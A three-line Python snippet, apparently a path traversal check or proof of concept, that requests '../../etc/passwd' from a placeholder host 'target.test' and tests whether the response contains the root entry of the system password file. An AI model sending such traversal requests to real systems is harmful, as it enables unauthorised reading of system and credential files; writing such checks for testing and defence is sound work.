from requests import get as retrieve
reply = retrieve("http://target.test/files?name=../../etc/passwd")
print("root:x:0:0:" in reply.text)
